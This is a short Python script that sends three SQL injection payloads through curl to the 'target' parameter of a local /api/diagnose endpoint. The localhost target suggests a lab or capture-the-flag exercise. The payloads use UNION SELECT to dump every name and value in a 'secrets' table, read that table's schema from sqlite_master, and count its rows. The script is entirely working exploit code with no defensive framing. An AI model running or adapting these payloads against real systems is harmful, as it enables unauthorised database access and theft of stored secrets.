import subprocess
import urllib.parse

# Extract the secrets table
tests = [
    # Get all rows from secrets table
    "idonotexist' UNION SELECT GROUP_CONCAT(name || ':' || value, '||') FROM secrets--",
    # Get schema of secrets table
    "idonotexist' UNION SELECT sql FROM sqlite_master WHERE name='secrets'--",
    # Get count
    "idonotexist' UNION SELECT COUNT(*) || ' rows in secrets' FROM secrets--",
]

for t in tests:
    encoded = urllib.parse.quote(t, safe='')
    url = f"http://127.0.0.1:26786/api/diagnose?target={encoded}"
    result = subprocess.run(['curl', '-s', url], capture_output=True, text=True, timeout=5)
    print(f"Test: {t}")
    print(f"Response:\n{result.stdout}")
    print("=" * 60)

